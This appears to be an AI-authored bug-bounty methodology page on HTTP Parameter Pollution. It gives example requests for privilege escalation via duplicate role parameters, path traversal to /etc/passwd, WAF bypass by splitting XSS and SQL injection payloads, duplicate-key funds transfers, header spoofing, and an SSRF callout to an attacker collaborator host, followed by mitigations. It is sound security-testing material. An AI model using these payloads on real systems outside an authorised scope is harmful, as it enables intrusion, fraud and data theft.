# REST API HTTP Parameter Pollution (HPP)

**Category:** API Security
**Sub-Category (if any):** REST/HTTP Parameter Pollution
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: API parameter manipulation testing is permitted; authentication bypass via pollution may be eligible for high/critical impact.
- Legal note: [Reference to internal rule]^[Rule-7.2]

## 2. Overview
HTTP Parameter Pollution (HPP) exploits how web servers and application frameworks handle duplicate HTTP parameters. When an attacker supplies the same parameter name multiple times (e.g., `?role=user&role=admin`), different technologies resolve the conflict differently: some take the first value, some the last, some concatenate both, and some produce an array. This ambiguity can be abused to bypass WAF rules (by splitting a malicious payload across duplicate parameters), override access controls (by injecting a second `role` or `admin` parameter), manipulate server-side logic (by injecting unexpected array values), or poison request logs (by injecting newlines or special characters). HPP is most dangerous when combined with IDOR or auth bypass vulnerabilities, enabling an attacker to escalate privileges or access unauthorized data through parameter precedence confusion.

## 3. Required Tools & Versions
| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| Burp Suite Professional | v2024.1 | N/A (commercial) | [Link][^burp-source] |
| curl | v7.88+ | system package manager | [Link][^curl-source] |
| Python 3 | v3.11+ | system package manager | [Link][^python-source] |
| mitmproxy | v10.0.0 | `pip install mitmproxy` | [Link][^mitmproxy-source] |

## 4. Step-by-Step Procedure

### Phase 1 — Detect Parameter Handling Behavior
1. Identify a parameter that modifies server behavior (e.g., `role`, `admin`, `user_id`, `action`, `method`, `redirect_url`).
2. Send three requests to determine the server's duplicate-parameter resolution strategy:
   ```
   # Test 1: single parameter (baseline)
   GET /api/profile?role=user
   Authorization: Bearer <token>
   Response: {"role":"user","permissions":["read"]}

   # Test 2: duplicate with different values
   GET /api/profile?role=user&role=admin

   # Test 3: reversed order
   GET /api/profile?role=admin&role=user
   ```
3. Interpret the response to determine the resolution rule:
   | Behavior | Example Framework | Rule |
   |----------|-------------------|------|
   | First value wins | ASP.NET, PHP (certain configs) | `?a=1&a=2` → first wins |
   | Last value wins | Node.js Express (default), Python Django, Ruby on Rails | `?a=1&a=2` → last wins |
   | Array/List | Python Flask (`request.args.getlist`), PHP (`a[]` syntax) | `?a=1&a=2` → `["1","2"]` |
   | Concatenated | Java Tomcat, Apache `mod_rewrite` passthrough | `?a=1&a=2` → "1,2" |
   | Error / 400 | Strict parsers | Rejects request entirely |

### Phase 2 — Server-Side Concatenation Abuse
4. If the server concatenates values (e.g., Tomcat), exploit delimiter injection:
   ```
   # Normal: ?page=1
   # Polluted: ?page=1&page=../../etc/passwd
   # Server interprets: page="1,../../etc/passwd" → path traversal if used in include()
   ```

### Phase 3 — WAF Bypass via Parameter Splitting
5. Split a blocked payload across two copies of the same parameter:
   ```
   # WAF blocks: ?q=<script>alert(1)</script>
   # Bypass: ?q=<script>&q=alert(1)&q=</script>
   # WAF sees individual fragments; server reassembles: "<script>alert(1)</script>"
   ```
6. For SQL injection WAF bypass:
   ```
   # Blocked: ?id=1 UNION SELECT * FROM users
   # Bypass: ?id=1 UNION&id=SELECT * FROM&id=users
   ```

### Phase 4 — POST Body Parameter Pollution
7. For POST endpoints, test both query string + body and duplicate body keys:
   ```http
   POST /api/transfer
   Content-Type: application/x-www-form-urlencoded

   amount=100&to_account=attacker&amount=1000000&to_account=victim
   ```
   ```http
   POST /api/transfer
   Content-Type: application/json

   {"amount":100,"to_account":"attacker","amount":1000000,"to_account":"victim"}
   ```
   Duplicate JSON keys — behavior varies by parser. Many parsers silently take the last value.

### Phase 5 — Header Parameter Pollution
8. Inject duplicate headers (some servers concatenate or take the first):
   ```
   GET /api/admin
   X-Forwarded-For: 127.0.0.1
   X-Forwarded-For: 10.0.0.1
   X-Real-IP: 127.0.0.1
   ```
   This can bypass IP-based access controls.

9. Test for HTTP verb override via duplicate headers:
   ```
   POST /api/delete-user
   Content-Type: application/json
   X-HTTP-Method: GET
   X-HTTP-Method: DELETE
   ```
   Some frameworks interpret the last override header, allowing a GET request to execute a DELETE operation.

### Phase 6 — Array Parameter Abuse
10. If the framework merges duplicate params into an array, test for logic flaws:
    ```
    # Expected: ?user_ids[]=1 → process user 1
    # Polluted: ?user_ids[]=1&user_ids[]=2&user_ids[]=3
    # If the server processes ALL elements without re-checking auth for each,
    # this bypasses IDOR for users 2 and 3.
    ```
11. Test type-confusion via array injection:
    ```
    # Normal: ?role=user
    # Polluted: ?role[]=admin
    # PHP might interpret this as array("admin") — if loosely compared, array != "admin" could bypass checks
    ```

> **Tip:** Always test both query-string and POST-body parameter pollution independently. Many frameworks handle them differently: PHP's `$_GET` picks the last value while `$_POST` picks the first. Also test combinations — a parameter sent in both `application/x-www-form-urlencoded` body and the query string can produce unexpected precedence behavior at the framework level versus the application layer.

## 5. Verification & Validation
- Confirm the polluted parameter actually changes application behavior (e.g., the response grants admin privileges, reveals another user's data, or processes a different amount in a financial transaction).
- Show three HTTP requests side by side in the report:
  1. Baseline (normal parameter) — expected behavior.
  2. Polluted — confirms impact (e.g., unauthorized admin access).
  3. Reversed pollute order — confirms which value wins, aiding the developer's reproduction.
- For WAF bypass: demonstrate that the blocked payload fails without pollution, while the split payload succeeds.
- Capture any response differences that prove the server concatenated, array-merged, or used the polluted value.

## 6. Impact Assessment
- **CWE:** CWE-235 (Improper Handling of Extra Parameters) / CWE-454 (Unintentional Function Call via Parameter Pollution)
- **CVSS v3.1:** 4.3–8.6 depending on chain. HPP alone is typically low-medium (4.3, AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N). When chained with IDOR, auth bypass, or WAF bypass leading to code execution: up to 9.1.
- **Real-world consequences:** Privilege escalation (e.g., `role=user&role=admin`), IDOR bypass (bypassing per-resource auth via array parameters), WAF bypass enabling full exploitation of SQLi/XSS, SSRF via parameter splitting (e.g., `url=internal&url=http://attacker.burpcollaborator.net`), and in rare cases, server-side request smuggling when combined with CRLF injection in duplicate headers.

## 7. Mitigation & Defense Recommendations
- **Short-term:** WAF rules that flag or reject requests with duplicate parameter names on sensitive endpoints (e.g., `role`, `admin`, `amount`, `price`). Ensure the application always reads the parameter via the framework's documented "last value" (or "first value") mechanism consistently.
- **Long-term:** Enforce strict parameter parsing — reject requests with duplicate keys at the framework middleware level. Use JSON-only APIs with schema validation to prevent duplicate keys from being silently concatenated or array-merged. Validate authorization on a per-resource basis in server-side logic, never trusting a single parameter check at the controller level.

## 8. Rule Mapping
| Internal Rule ID | Description |
|------------------|-------------|
| Rule-7.2 | Auth bypass IDOR hunting — HPP resulting in unauthorized access to another user's resources directly maps to IDOR auth bypass chain findings. |

## 9. References
[^1]: OWASP — Testing for HTTP Parameter Pollution. https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/04-Testing_for_HTTP_Parameter_Pollution (accessed 2026-07-06).
[^2]: OWASP — Parameter Pollution Cheat Sheet. https://owasp.org/www-pdf-archive/AppsecEU09_CarettoniDiPaola_v0.8.pdf (accessed 2026-07-06).
[^3]: Empirical study — "HTTP Parameter Pollution" by Stefano Di Paola & Luca Carettoni. https://wiki.owasp.org/images/b/ba/AppsecEU09_CarettoniDiPaola_v0.8.pdf (accessed 2026-07-06).
[^burp-source]: https://portswigger.net/burp (accessed 2026-07-06).
[^curl-source]: https://curl.se/ (accessed 2026-07-06).
[^python-source]: https://www.python.org/ (accessed 2026-07-06).
[^mitmproxy-source]: https://mitmproxy.org/ (accessed 2026-07-06).
[^Rule-7.2]: Auth bypass IDOR hunting — Internal policy on auth-bypass chain findings.
